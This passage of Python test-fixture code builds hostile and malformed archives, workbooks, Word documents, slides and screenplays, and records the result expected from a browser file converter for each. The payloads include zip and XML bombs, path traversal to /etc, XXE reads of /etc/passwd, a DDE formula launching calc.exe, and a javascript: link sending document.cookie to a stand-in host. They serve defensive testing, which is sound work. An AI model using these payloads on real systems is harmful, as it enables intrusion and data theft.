    tar_of(FILE, (tar_header(b"./readme.txt", 5), b"other")),
    "Two files that are the same file by two spellings of its name.",
    "tar", node="fails", note=SAME_NAME,
)
arch(
    "no-end-marker.tar",
    tar_of(FILE, end=False),
    "Valid, but without the two empty blocks that close a TAR. The file ends where a file "
    "would end, and that is enough.",
    "tar", node="succeeds",
)
arch(
    "picture-named.tar",
    GOOD,
    "A PNG with a .tar name.",
    "png", node="succeeds", mismatch=True,
)

BIG_TAR = tar_of(*[(tar_header(b"file%02d.txt" % i, 4000), bytes(random.Random(i).randrange(32, 127) for _ in range(4000))) for i in range(12)])
arch(
    "truncated.tar.gz",
    gz(BIG_TAR)[: len(gz(BIG_TAR)) // 2],
    "A TAR.GZ cut off half-way.",
    "tgz", node="fails", note=NOT_TGZ,
)
arch(
    "bomb.tar.gz",
    gz(tar_of((tar_header(b"zeros.bin", 400 * 1024 * 1024), b"\0" * (400 * 1024 * 1024)))),
    "Four hundred megabytes of nothing in a TAR, squeezed to 390 kilobytes. Unpacking stops "
    "at the limit.",
    "tgz", node="fails", note=UNPACKS_TOO_BIG,
)
arch(
    "ten-thousand-and-one-files.tar.gz",
    gz(tar_of(*[(tar_header(b"f%05d" % i), b"") for i in range(10_001)])),
    "Ten thousand and one empty files: five megabytes of headers that squeeze to a few "
    "kilobytes.",
    "tgz", node="fails", note=TOO_MANY_FILES,
)
arch(
    "climbs-out.tar.gz",
    gz(tar_of(FILE, (tar_header(b"../../../etc/cron.d/evil", 18), b"* * * * * root sh\n"))),
    "A file named with ../, inside a TAR.GZ.",
    "tgz", node="fails", note=ESCAPES,
)
damaged = bytearray(gz(BIG_TAR))
for i in range(len(damaged) * 2 // 3, len(damaged) * 2 // 3 + 100):
    damaged[i] ^= 0xFF
arch(
    "damaged.tar.gz",
    bytes(damaged),
    "A sound TAR.GZ with a hundred bytes of its packed data inverted, two thirds of the way in.",
    "tgz", node="fails", note=NOT_TGZ,
)
arch(
    "words-squeezed.tar.gz",
    gz(b"This is a sentence, not an archive.\n" * 20),
    "A gzip file with a .tar.gz name that holds text and no TAR.",
    "unregistered",
)
arch(
    "zip-named.tar.gz",
    GOOD_ZIP,
    "A sound ZIP with a .tar.gz name.",
    "zip", node="succeeds", mismatch=True,
)

# --- workbooks: XLSX ------------------------------------------------------------------------------
# A workbook is a ZIP of XML, so it inherits what goes wrong with both: bombs in the ZIP, bombs
# in the XML, parts that point outside the file. And it has trouble of its own: formulas that
# run programs, links to other people's servers, sheets that are hidden. Each is converted to
# JSON.
G = "workbooks"
import zipfile as _zipfile

NOT_BOOK = "This file is not a valid XLSX workbook"
BOOK_TOO_BIG = "This workbook is too large to convert in a browser"
SHEET_NS = "http://schemas.openxmlformats.org/spreadsheetml/2006/main"


def book_parts():
    with _zipfile.ZipFile(os.path.join(FIXTURES, "xlsx/sample.xlsx")) as z:
        return {name: z.read(name) for name in z.namelist()}


def book(change=None, extra=None) -> bytes:
    """The sample workbook with parts replaced (bytes), removed (None) or added."""
    parts = book_parts()
    for name, body in (change or {}).items():
        if body is None:
            parts.pop(name, None)
        else:
            parts[name] = body
    parts.update(extra or {})
    out = _io.BytesIO()
    with _zipfile.ZipFile(out, "w", _zipfile.ZIP_DEFLATED) as z:
        for name, body in parts.items():
            info = _zipfile.ZipInfo(name, (2026, 11, 23, 12, 0, 0))
            info.compress_type = _zipfile.ZIP_DEFLATED
            z.writestr(info, body)
    return out.getvalue()


def sheet(rows: str, before: str = "") -> bytes:
    return ('<?xml version="1.0"?>%s<worksheet xmlns="%s"><sheetData>%s</sheetData></worksheet>' % (before, SHEET_NS, rows)).encode()


def text_cell(at, value):
    return '<c r="%s" t="inlineStr"><is><t>%s</t></is></c>' % (at, value)


def work(name, data, why, detect, **more):
    trap(name, data, why, detect, group=G, **more)


SAMPLE_BOOK = book()
work(
    "truncated.xlsx",
    SAMPLE_BOOK[: len(SAMPLE_BOOK) // 2],
    "A workbook cut off half-way. It is a ZIP, and the list of what it holds is at the end.",
    "xlsx", node="fails", note=NOT_BOOK,
)
work(
    "entity-bomb.xlsx",
    book({"xl/worksheets/sheet2.xml": sheet('<row r="1">' + text_cell("A1", "name") + '</row><row r="2">' + text_cell("A2", "&a8;") + "</row>", "<!DOCTYPE l [" + xml_entities.decode() + "]>")}),
    'The "billion laughs" inside a sheet: one cell that stands for a gigabyte of the letter a. '
    "A workbook's XML never defines shorthand of its own, and one that does is refused.",
    "xlsx", node="fails", note=NOT_BOOK,
)
work(
    "reads-a-local-file.xlsx",
    book({"xl/sharedStrings.xml": b'<?xml version="1.0"?><!DOCTYPE sst [<!ENTITY x SYSTEM "file:///etc/passwd">]><sst xmlns="' + SHEET_NS.encode() + b'"><si><t>&x;</t></si></sst>'}),
    "The text shared between cells asks the reader to fetch a file from the computer and put "
    "it in a cell.",
    "xlsx", node="fails", note=NOT_BOOK,
)
work(
    "bomb-inside.xlsx",
    book({"xl/worksheets/sheet2.xml": sheet('<row r="1">' + text_cell("A1", "x") + "</row>" + " " * (300 * 1024 * 1024))}),
    "A sheet of three hundred megabytes of spaces, packed into the workbook as 290 kilobytes.",
    "xlsx", node="fails", note=BOOK_TOO_BIG,
)
work(
    "formulas-that-run-programs.xlsx",
    book({"xl/worksheets/sheet2.xml": sheet(
        '<row r="1">' + text_cell("A1", "name") + text_cell("B1", "amount") + "</row>"
        "<row r=\"2\">" + text_cell("A2", "Ada") + "<c r=\"B2\"><f>cmd|' /C calc.exe'!A0</f><v>0</v></c></row>"
        '<row r="3">' + text_cell("A3", "Grace") + '<c r="B3" t="str"><f>WEBSERVICE("http://elsewhere.example/?"&amp;A2)</f><v>ok</v></c></row>'
    )}),
    "Two formulas: one that asks Windows to start a program, and one that sends a cell to "
    "another site. Neither is worked out and neither is carried across; what is read is the "
    "value each last showed.",
    "xlsx", node="succeeds", absent="calc.exe",
)
work(
    "linked-to-elsewhere.xlsx",
    book(extra={
        "xl/externalLinks/externalLink1.xml": b'<?xml version="1.0"?><externalLink xmlns="' + SHEET_NS.encode() + b'"><externalBook r:id="rId1" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"/></externalLink>',
        "xl/externalLinks/_rels/externalLink1.xml.rels": b'<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/externalLinkPath" Target="http://elsewhere.example/prices.xlsx" TargetMode="External"/></Relationships>',
        "xl/vbaProject.bin": b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"macro" * 100,
    }),
    "A workbook that draws figures from a file on another site when it is opened, and carries "
    "a macro. Neither part is ever opened.",
    "xlsx", node="succeeds", absent="elsewhere.example",
)
work(
    "every-sheet-hidden.xlsx",
    book({"xl/workbook.xml": book_parts()["xl/workbook.xml"].replace(b'<sheet name="People"', b'<sheet name="People" state="hidden"').replace(b'<sheet name="Totals"', b'<sheet name="Totals" state="veryHidden"')}),
    "A workbook in which every sheet is hidden. What is hidden is not what its owner meant to "
    "hand over, and is not read.",
    "xlsx", node="fails", note="This workbook has no rows in it",
)
work(
    "sheet-is-outside-the-workbook.xlsx",
    book({"xl/_rels/workbook.xml.rels": book_parts()["xl/_rels/workbook.xml.rels"].replace(b"worksheets/sheet2.xml", b"../../../../etc/passwd").replace(b"worksheets/sheet3.xml", b"../../x")}),
    "The workbook says its sheets are files outside the workbook.",
    "xlsx", node="fails", note=NOT_BOOK,
)
work(
    "last-cell-of-the-sheet.xlsx",
    book({"xl/worksheets/sheet2.xml": sheet('<row r="1">' + text_cell("XFD1", "far") + '</row><row r="2"><c r="XFD2"><v>1</v></c></row>')}),
    "Valid: one value in the last column a sheet has, sixteen thousand columns from the first.",
    "xlsx", node="succeeds",
)
work(
    "small-in-the-file-vast-when-laid-out.xlsx",
    book({"xl/worksheets/sheet2.xml": sheet("".join('<row r="%d"><c r="XFD%d"><v>1</v></c></row>' % (i, i) for i in range(1, 2001)))}),
    "Two thousand cells, one to a row, each in the last column of the sheet. Laid out as a "
    "table that is thirty-two million cells. Counted by the room it takes, not by the cells "
    "in the file.",
    "xlsx", node="fails", note=BOOK_TOO_BIG,
)
work(
    "cell-beyond-the-sheet.xlsx",
    book({"xl/worksheets/sheet2.xml": sheet('<row r="1">' + text_cell("ZZZ1", "beyond") + '</row><row r="2"><c r="ZZZ2"><v>1</v></c></row>')}),
    "A cell in a column past the last one a sheet has.",
    "xlsx", node="fails", note=NOT_BOOK,
)
work(
    "a-row-of-two-million-cells.xlsx",
    book({"xl/worksheets/sheet2.xml": sheet('<row r="1">' + "<c><v>1</v></c>" * 2_000_000 + "</row>")}),
    "One row of two million cells, none of which says where it is. Four million tags: counted, and turned away, before any is read.",
    "xlsx", node="fails", note=BOOK_TOO_BIG,
)
work(
    "dates-that-are-not-days.xlsx",
    book({"xl/worksheets/sheet2.xml": sheet('<row r="1">' + text_cell("A1", "when") + '</row><row r="2"><c r="A2" s="1"><v>-5</v></c></row><row r="3"><c r="A3" s="1"><v>1e300</v></c></row><row r="4"><c r="A4" s="1"><v>NaN</v></c></row>')}),
    "Cells shown as dates whose numbers are no day there has been: minus five, a one with "
    "three hundred noughts, and not a number at all. Each is left as what it is.",
    "xlsx", node="succeeds",
)
work(
    "no-list-of-sheets.xlsx",
    book({"xl/workbook.xml": None}),
    "A workbook with its sheets inside and without the part that lists them.",
    "xlsx", node="fails", note=NOT_BOOK,
)
work(
    "locked-with-a-password.xlsx",
    b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\0" * 16 + b"\x3e\x00\x03\x00\xfe\xff\x09\x00" + b"\0" * 480 + b"E\0n\0c\0r\0y\0p\0t\0e\0d\0P\0a\0c\0k\0a\0g\0e\0" + b"\0" * 480,
    "A workbook locked with a password is not a ZIP at all: it is kept in an older kind of "
    "container, scrambled. Recognised as that, and not converted.",
    "unregistered",
)
work(
    "picture-named.xlsx",
    GOOD,
    "A PNG with an .xlsx name.",
    "png", node="succeeds", mismatch=True,
)
work(
    "archive-named.xlsx",
    GOOD_ZIP,
    "An ordinary ZIP with an .xlsx name. A workbook is a ZIP, but a ZIP is not a workbook.",
    "zip", node="succeeds", mismatch=True,
)
work(
    "workbook-named.zip",
    SAMPLE_BOOK,
    "A sound workbook with a .zip name. It is converted as the workbook it is, not unpacked.",
    "xlsx", node="succeeds", mismatch=True,
)
work(
    "table-named.xlsx",
    b"id,name\n1,Ada\n2,Grace\n",
    "A CSV with an .xlsx name, as some programs save when asked for 'Excel'.",
    "unknown",
)

# --- documents: DOCX ------------------------------------------------------------------------------
# A Word document is a ZIP of XML like a workbook, with the same bombs. Its own trouble is what
# it carries besides its text: links that are code, pictures and templates fetched from other
# sites when it is opened, macros, and words its author deleted or hid and believes are gone.
# Each is converted to HTML.
G = "documents"
NOT_DOC = "This file is not a valid DOCX document"
WNS = 'xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"'


def doc_parts():
    with _zipfile.ZipFile(os.path.join(FIXTURES, "docx/sample.docx")) as z:
        return {name: z.read(name) for name in z.namelist()}


def doc(change=None, extra=None) -> bytes:
    parts = doc_parts()
    for name, body in (change or {}).items():
        if body is None:
            parts.pop(name, None)
        else:
            parts[name] = body
    parts.update(extra or {})
    out = _io.BytesIO()
    with _zipfile.ZipFile(out, "w", _zipfile.ZIP_DEFLATED) as z:
        for name, body in parts.items():
            info = _zipfile.ZipInfo(name, (2026, 11, 23, 12, 0, 0))
            info.compress_type = _zipfile.ZIP_DEFLATED
            z.writestr(info, body)
    return out.getvalue()


def body_of(inner: str, before: str = "") -> bytes:
    return ('<?xml version="1.0"?>%s<w:document %s><w:body>%s</w:body></w:document>' % (before, WNS, inner)).encode()


def words(text):
    return "<w:p><w:r><w:t>%s</w:t></w:r></w:p>" % text


def docu(name, data, why, detect, **more):
    trap(name, data, why, detect, group=G, **more)


SAMPLE_DOC = doc()
RELS = doc_parts()["word/_rels/document.xml.rels"]
docu(
    "truncated.docx",
    SAMPLE_DOC[: len(SAMPLE_DOC) // 2],
    "A Word document cut off half-way.",
    "docx", node="fails", note=NOT_DOC,
)
docu(
    "entity-bomb.docx",
    doc({"word/document.xml": body_of(words("&a8;"), "<!DOCTYPE l [" + xml_entities.decode() + "]>")}),
    'The "billion laughs" as a paragraph: one line that stands for a gigabyte of the letter a.',
    "docx", node="fails", note=NOT_DOC,
)
docu(
    "reads-a-local-file.docx",
    doc({"word/document.xml": body_of(words("&x;"), '<!DOCTYPE l [<!ENTITY x SYSTEM "file:///etc/passwd">]>')}),
    "A paragraph that asks the reader to fetch a file from the computer and print it.",
    "docx", node="fails", note=NOT_DOC,
)
docu(
    "shorthand-after-a-long-comment.docx",
    doc({"word/document.xml": body_of(words("x"), before="<!--" + "x" * 5000 + '--><!DOCTYPE w:document [<!ENTITY s "words from nowhere">]>')}),
    "A document whose text declares shorthand of its own after a comment five thousand letters long, past where the check once looked. Office files never declare any, and the whole part is looked at.",
    "docx", node="fails", note="This file is not a valid DOCX document",
)
docu(
    "bomb-inside.docx",
    doc({"word/document.xml": body_of(words("x") + " " * (300 * 1024 * 1024))}),
    "A document whose text part is three hundred megabytes of spaces, packed to 290 kilobytes.",
    "docx", node="fails", note="This document is too large to convert in a browser",
)
docu(
    "link-that-is-code.docx",
    doc({"word/_rels/document.xml.rels": RELS.replace(b"https://omsett.com", b"javascript:fetch('http://elsewhere.example/'+document.cookie)")}),
    "A link whose address is a script. In Word it does nothing; on the web page made from the "
    "document it would run. The words are kept and the address is not.",
    "docx", node="succeeds", absent="javascript",
)
docu(
    "fetches-a-picture.docx",
    doc({"word/_rels/document.xml.rels": RELS.replace(b'Target="media/image1.png"', b'Target="http://elsewhere.example/seen.png" TargetMode="External"')}),
    "A picture that is not in the document but on another site, fetched each time the document "
    "is opened, which tells that site who opened it and when. It is not fetched, and its "
    "address is not carried into the page.",
    "docx", node="succeeds", absent="elsewhere.example",
)
docu(
    "fetches-a-template.docx",
    doc(extra={
        "word/settings.xml": ('<?xml version="1.0"?><w:settings %s><w:attachedTemplate r:id="rId1"/></w:settings>' % WNS).encode(),
        "word/_rels/settings.xml.rels": b'<?xml version="1.0"?><Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="http://elsewhere.example/evil.dotm" TargetMode="External"/></Relationships>',
        "word/vbaProject.bin": b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"Sub AutoOpen() Shell(cmd) End Sub" * 20,
    }),
    "A document that loads its template, macros included, from another site when opened, and "
    "carries a macro of its own. Neither part is ever opened.",
    "docx", node="succeeds", absent="AutoOpen",
)
docu(
    "web-page-inside.docx",
    doc(
        {"word/document.xml": body_of(words("The visible text.") + '<w:altChunk r:id="rId9"/>')},
        {"word/afchunk.html": b"<html><body><script>alert(1)</script><h1>Smuggled</h1></body></html>"},
    ),
    "A document with a whole web page tucked inside it, script and all, for Word to paste in "
    "when it opens. It is not read.",
    "docx", node="succeeds", absent="Smuggled",
)
docu(
    "what-was-deleted.docx",
    doc({"word/document.xml": body_of(
        '<w:p><w:r><w:t xml:space="preserve">The price is </w:t></w:r><w:del w:id="1"><w:r><w:delText>SECRET-OLD-PRICE</w:delText></w:r></w:del>'
        '<w:ins w:id="2"><w:r><w:t>agreed</w:t></w:r></w:ins><w:r><w:rPr><w:vanish/></w:rPr><w:t> SECRET-HIDDEN-NOTE</w:t></w:r></w:p>'
    )}),
    "Words deleted with changes tracked, and words formatted as hidden. Both are still in the "
    "file, and neither is what the document says. Neither is carried across.",
    "docx", node="succeeds", absent="SECRET-",
)
docu(
    "tables-two-hundred-deep.docx",
    doc({"word/document.xml": body_of("<w:tbl><w:tr><w:tc>" * 200 + words("deep") + "</w:tc></w:tr></w:tbl>" * 200)}),
    "A table inside a table, two hundred times over.",
    "docx", node="fails", note=NOT_DOC,
)
docu(
    "no-text-part.docx",
    doc({"word/document.xml": None}),
    "A document with its styles and pictures and without the part that holds its text.",
    "docx", node="fails", note=NOT_DOC,
)
docu(
    "empty-paragraphs.docx",
    doc({"word/document.xml": body_of("<w:p/>" * 50)}),
    "Fifty paragraphs with nothing in any of them.",
    "docx", node="fails", note="This document has no text in it to convert",
)
docu(
    "picture-named.docx",
    GOOD,
    "A PNG with a .docx name.",
    "png", node="succeeds", mismatch=True,
)
docu(
    "archive-named.docx",
    GOOD_ZIP,
    "An ordinary ZIP with a .docx name.",
    "zip", node="succeeds", mismatch=True,
)
docu(
    "workbook-named.docx",
    SAMPLE_BOOK,
    "A workbook with a .docx name. Both are ZIPs of XML, and they are told apart by what is "
    "inside.",
    "xlsx", node="succeeds", mismatch=True,
)
docu(
    "document-named.zip",
    SAMPLE_DOC,
    "A sound Word document with a .zip name. It is converted as the document it is.",
    "docx", node="succeeds", mismatch=True,
)
docu(
    "older-word.doc",
    b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\0" * 16 + b"\x3e\x00\x03\x00\xfe\xff\x09\x00" + b"\0" * 480 + b"W\0o\0r\0d\0D\0o\0c\0u\0m\0e\0n\0t\0" + b"\0" * 480,
    "The opening bytes of the older kind of Word document, from before 2007, and its name, and nothing else. Omsett reads such documents now, and this is not one that can be followed.",
    "doc", node="fails", note="This file is not a valid DOC document",
)

# --- presentations: PPTX --------------------------------------------------------------------------
# A presentation is a ZIP of XML like a document, with the same bombs and the same things
# fetched from elsewhere. What is its own is what the presenter kept from the audience: slides
# that are hidden, and the notes they read from. Each is converted to HTML.
G = "slides"
NOT_DECK = "This file is not a valid PPTX presentation"


def deck_parts():
    with _zipfile.ZipFile(os.path.join(FIXTURES, "pptx/sample.pptx")) as z:
        return {name: z.read(name) for name in z.namelist()}


def deck(change=None, extra=None) -> bytes:
    parts = deck_parts()
    for name, body in (change or {}).items():
        if body is None:
            parts.pop(name, None)
        else:
            parts[name] = body
    parts.update(extra or {})
    out = _io.BytesIO()
    with _zipfile.ZipFile(out, "w", _zipfile.ZIP_DEFLATED) as z:
        for name, body in parts.items():
            info = _zipfile.ZipInfo(name, (2026, 11, 23, 12, 0, 0))
            info.compress_type = _zipfile.ZIP_DEFLATED
            z.writestr(info, body)
    return out.getvalue()


def slides(name, data, why, detect, **more):
    trap(name, data, why, detect, group=G, **more)


SAMPLE_DECK = deck()
DECK = deck_parts()
FIRST = DECK["ppt/slides/slide1.xml"]
slides(
    "truncated.pptx",
    SAMPLE_DECK[: len(SAMPLE_DECK) // 2],
    "A presentation cut off half-way.",
    "pptx", node="fails", note=NOT_DECK,
)
slides(
    "entity-bomb.pptx",
    deck({"ppt/slides/slide1.xml": FIRST.replace(b"<p:sld ", b"<!DOCTYPE l [" + xml_entities + b"]><p:sld ", 1).replace(b"Omsett", b"&a8;", 1)}),
    'The "billion laughs" as a slide title.',
    "pptx", node="fails", note=NOT_DECK,
)
slides(
    "bomb-inside.pptx",
    deck({"ppt/slides/slide1.xml": FIRST + b" " * (300 * 1024 * 1024)}),
    "A slide of three hundred megabytes of spaces, packed to 290 kilobytes.",
    "pptx", node="fails", note="This presentation is too large to convert in a browser",
)
slides(
    "what-the-audience-was-not-shown.pptx",
    SAMPLE_DECK,
    "A sound presentation with a hidden slide and speaker's notes, both marked. Neither was "
    "shown to the audience and neither is carried across.",
    "pptx", node="succeeds", absent="SECRET-",
)
slides(
    "link-that-is-code.pptx",
    deck({"ppt/slides/_rels/slide2.xml.rels": DECK["ppt/slides/_rels/slide2.xml.rels"].replace(b"https://omsett.com", b"javascript:fetch('http://elsewhere.example/')")}),
    "A link on a slide whose address is a script. The words are kept and the address is not.",
    "pptx", node="succeeds", absent="javascript",
)
slides(
    "runs-a-program-when-clicked.pptx",
    deck({"ppt/slides/_rels/slide2.xml.rels": DECK["ppt/slides/_rels/slide2.xml.rels"].replace(b"https://omsett.com", b"file:///C:/Windows/System32/calc.exe")}),
    "A link on a slide that starts a program on the computer when clicked during the show.",
    "pptx", node="succeeds", absent="calc.exe",
)
slides(
    "fetches-a-picture.pptx",
    deck({"ppt/slides/_rels/slide3.xml.rels": DECK["ppt/slides/_rels/slide3.xml.rels"].replace(b'Target="../media/image1.png"', b'Target="http://elsewhere.example/seen.png" TargetMode="External"')}),
    "A picture kept on another site and fetched whenever the presentation is opened. It is "
    "not fetched, and its address is not carried into the page.",
    "pptx", node="succeeds", absent="elsewhere.example",
)
slides(
    "picture-is-outside-the-presentation.pptx",
    deck({"ppt/slides/_rels/slide3.xml.rels": DECK["ppt/slides/_rels/slide3.xml.rels"].replace(b"../media/image1.png", b"../../../../../etc/passwd")}),
    "A slide that says its picture is a file elsewhere on the computer.",
    "pptx", node="succeeds", absent="passwd",
)
slides(
    "every-slide-hidden.pptx",
    deck({name: body.replace(b"<p:sld ", b'<p:sld show="0" ', 1) for name, body in DECK.items() if name.startswith("ppt/slides/slide")}),
    "A presentation in which every slide is hidden.",
    "pptx", node="fails", note="This presentation has no text in it to convert",
)
slides(
    "one-slide-two-thousand-times.pptx",
    deck({"ppt/presentation.xml": DECK["ppt/presentation.xml"].replace(b'<p:sldId id="256" r:id="rId1"/>', b'<p:sldId id="256" r:id="rId1"/>' * 2000)}),
    "A list of slides that names the same slide two thousand times, so that reading the "
    "presentation reads it two thousand times.",
    "pptx", node="fails", note=NOT_DECK,
)
slides(
    "no-list-of-slides.pptx",
    deck({"ppt/presentation.xml": None}),
    "Slides, without the part that says which they are and in what order.",
    "pptx", node="fails", note=NOT_DECK,
)
slides(
    "groups-two-hundred-deep.pptx",
    deck({"ppt/slides/slide1.xml": FIRST.replace(b"<p:spTree>", b"<p:spTree>" + b"<p:grpSp>" * 200, 1).replace(b"</p:spTree>", b"</p:grpSp>" * 200 + b"</p:spTree>", 1)}),
    "A group of shapes inside a group of shapes, two hundred times over.",
    "pptx", node="fails", note=NOT_DECK,
)
slides(
    "picture-named.pptx",
    GOOD,
    "A PNG with a .pptx name.",
    "png", node="succeeds", mismatch=True,
)
slides(
    "document-named.pptx",
    SAMPLE_DOC,
    "A Word document with a .pptx name. Both are ZIPs of XML, told apart by what is inside.",
    "docx", node="succeeds", mismatch=True,
)
slides(
    "slides-named.zip",
    SAMPLE_DECK,
    "A sound presentation with a .zip name. It is converted as the presentation it is.",
    "pptx", node="succeeds", mismatch=True,
)
slides(
    "older-powerpoint.ppt",
    b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\0" * 16 + b"\x3e\x00\x03\x00\xfe\xff\x09\x00" + b"\0" * 480 + b"P\0o\0w\0e\0r\0P\0o\0i\0n\0t\0" + b"\0" * 480,
    "The opening of the container old Office files use, and the word PowerPoint, with no presentation inside: no directory of streams, and no stream named PowerPoint Document. It is not taken for a PPT.",
    "unregistered",
)

# --- screenplays: Fountain, Final Draft, Drafter --------------------------------------------------
# A script is text a writer typed, and writers type anything. Fountain has no invalid form, so
# what matters is what a script carries that is not the script: notes to self, scenes set aside,
# earlier drafts. Final Draft is XML, with XML's bombs. A Drafter package is a ZIP with a
# manifest that says which file inside is the script, and a manifest can lie. Each is converted
# to Final Draft (a Final Draft file, to Fountain).
G = "scripts"
import json as _json

NOT_FDX = "This file is not a valid Final Draft script"
NOT_PACKAGE = "This file is not a valid Drafter package"
NOTHING = "This script has nothing in it to convert"
DRAFTER_TYPE = b"application/vnd.drafter.package+zip"


def script(name, data, why, detect, **more):
    trap(name, data, why, detect, group=G, **more)


FOUNTAIN_SAMPLE = sample("fountain/sample.fountain")
FDX_SAMPLE = sample("fdx/sample.fdx")
DRAFTER_SAMPLE = sample("drafter/sample.drafter")

script(
    "what-the-writer-set-aside.fountain",
    FOUNTAIN_SAMPLE,
    "A sound script with a note to self, a scene set aside between /* and */, and headings of "
    "the writer's outline, each marked. None of them is the script, and none is carried "
    "across.",
    "fountain", node="succeeds", absent="SECRET-",
)
script(
    "marks-that-open-nothing.fountain",
    b"INT. ROOM - DAY\n\n" + b"*a _b " * 40_000 + b"\n\n" + b"/*" * 40_000 + b"\n\n" + b"[[" * 40_000 + b"\n",
    "Eighty thousand marks for emphasis that are never closed, then forty thousand openings "
    "of a set-aside block and forty thousand of a note, none closed either.",
    "fountain", node="succeeds",
)
script(
    "types-its-own-tags.fountain",
    b'INT. ROOM - DAY\n\n</Text></Paragraph><Paragraph Type="Scene Heading"><Text>INJECTED]]>&amp;<script>alert(1)</script>\n\nADA\n<Text Style="Bold">Hello</Text>\n',
    "A script whose action and dialogue are written as the tags of the file it will become. "
    "They are what a character typed, and are written as text.",
    "fountain", node="succeeds", absent='<Paragraph Type="Scene Heading"><Text>INJECTED',
)
script(
    "nothing-but-notes.fountain",
    b"[[Only a note to self.]]\n\n/* And a scene set aside.\nINT. NOWHERE - NIGHT\n*/\n\n# An outline heading\n\n= A summary.\n",
    "A file of notes, set-aside material and outline, with no script in it.",
    "fountain", node="fails", note=NOTHING,
)
script(
    "picture-named.fountain",
    GOOD,
    "A PNG with a .fountain name. A name can say that text is a script; it cannot make text "
    "of a picture.",
    "png", node="succeeds", mismatch=True,
)
script(
    "latin-1.fountain",
    "INT. CAFÉ - DAY\n\nZOË\nDéjà vu.\n".encode("latin-1"),
    "A script saved in an older encoding.",
    "unknown",
)

script(
    "truncated.fdx",
    FDX_SAMPLE[: len(FDX_SAMPLE) // 2],
    "A Final Draft script cut off half-way, in the middle of a tag.",
    "fdx", node="fails", note=NOT_FDX,
)
script(
    "entity-bomb.fdx",
    b'<?xml version="1.0"?>\n<!DOCTYPE FinalDraft [' + xml_entities + b']>\n<FinalDraft DocumentType="Script"><Content><Paragraph Type="Action"><Text>&a8;</Text></Paragraph></Content></FinalDraft>\n',
    'The "billion laughs" as a line of action.',
    "fdx", node="fails", note=NOT_FDX,
)
script(
    "reads-a-local-file.fdx",
    b'<?xml version="1.0"?>\n<!DOCTYPE FinalDraft [<!ENTITY x SYSTEM "file:///etc/passwd">]>\n<FinalDraft><Content><Paragraph Type="Action"><Text>&x;</Text></Paragraph></Content></FinalDraft>\n',
    "A script that asks the reader to fetch a file from the computer and print it as action.",
    "fdx", node="fails", note=NOT_FDX,
)
script(
    "notes-and-revisions.fdx",
    FDX_SAMPLE,
    "A sound script with a note attached to a line and a named revision, each marked. Neither "
    "is the script.",
    "fdx", node="succeeds", absent="SECRET-",
)
script(
    "no-script-inside.fdx",
    b'<?xml version="1.0"?>\n<FinalDraft DocumentType="Script"><TitlePage><Content><Paragraph><Text>A TITLE</Text></Paragraph></Content></TitlePage></FinalDraft>\n',
    "A title page and no script.",
    "fdx", node="fails", note=NOT_FDX,
)
script(
    "empty-paragraphs.fdx",
    b'<?xml version="1.0"?>\n<FinalDraft><Content>' + b'<Paragraph Type="Action"><Text></Text></Paragraph>' * 500 + b"</Content></FinalDraft>\n",
    "Five hundred paragraphs with nothing in any of them.",
    "fdx", node="fails", note=NOTHING,
)
script(
    "speeches-nested-a-thousand-deep.fdx",
    b'<?xml version="1.0"?>\n<FinalDraft><Content>' + b"<Paragraph><DualDialogue>" * 1000 + b'<Paragraph Type="Action"><Text>deep</Text></Paragraph>' + b"</DualDialogue></Paragraph>" * 1000 + b"</Content></FinalDraft>\n",
    "Two characters speaking at once, inside two characters speaking at once, a thousand "
    "times over.",
    "fdx", node="fails", note=NOT_FDX,
)
script(
    "data-named.fdx",
    b"<people><person><name>Ada</name></person></people>\n",
    "Ordinary XML with an .fdx name. It is data, and is converted as data.",
    "xml", node="succeeds", mismatch=True,
)
script(
    "script-named.xml",
    FDX_SAMPLE,
    "A sound Final Draft script with an .xml name. It is XML, and it is a script first.",
    "fdx", node="succeeds", mismatch=True,
)


def package(manifest=None, files=None, first=("mimetype", DRAFTER_TYPE)):
    """A Drafter package. The manifest is a dict changed from the sample's, or raw bytes."""
    with _zipfile.ZipFile(_io.BytesIO(DRAFTER_SAMPLE)) as z:
        parts = {n: z.read(n) for n in z.namelist()}
    base = _json.loads(parts["drafter.json"])
    if isinstance(manifest, dict):
        base.update(manifest)
        parts["drafter.json"] = _json.dumps(base).encode()
    elif manifest is not None:
        parts["drafter.json"] = manifest
    parts.update(files or {})
    parts.pop("mimetype")
    out = _io.BytesIO()
    with _zipfile.ZipFile(out, "w") as z:
        z.writestr(_zipfile.ZipInfo(first[0], (2026, 11, 23, 12, 0, 0)), first[1])
        for n, body in parts.items():
            if body is None:
                continue
            info = _zipfile.ZipInfo(n, (2026, 11, 23, 12, 0, 0))
            info.compress_type = _zipfile.ZIP_DEFLATED
            z.writestr(info, body)
    return out.getvalue()


script(
    "the-papers-beside-the-script.drafter",
    DRAFTER_SAMPLE,
    "A sound package holding, beside the script, an earlier draft, material the writer cut "
    "and their workbook, each marked. Those are the writer's own papers. The script is "
    "converted, and none of them goes with it.",
    "drafter", node="succeeds", absent="SECRET-",
)
script(
    "truncated.drafter",
    DRAFTER_SAMPLE[: len(DRAFTER_SAMPLE) // 2],
    "A package cut off half-way.",
    "drafter", node="fails", note=NOT_PACKAGE,
)
script(
    "script-is-outside-the-package.drafter",
    package({"main": "../../../etc/passwd"}),
    "The manifest says the script is a file outside the package.",
    "drafter", node="fails", note=NOT_PACKAGE,
)
script(
    "script-is-not-there.drafter",
    package({"main": "Another Film.fountain"}),
    "The manifest names a script that is not in the package.",
    "drafter", node="fails", note=NOT_PACKAGE,
)
script(
    "manifest-is-not-json.drafter",
    package(b'{"format": "drafter-package", "main": '),
    "A manifest that stops in the middle.",
    "drafter", node="fails", note=NOT_PACKAGE,
)
script(
    "manifest-is-two-megabytes.drafter",
    package({"note": "x" * (2 * 1024 * 1024)}),
    "A manifest twice the size the format allows one to be.",
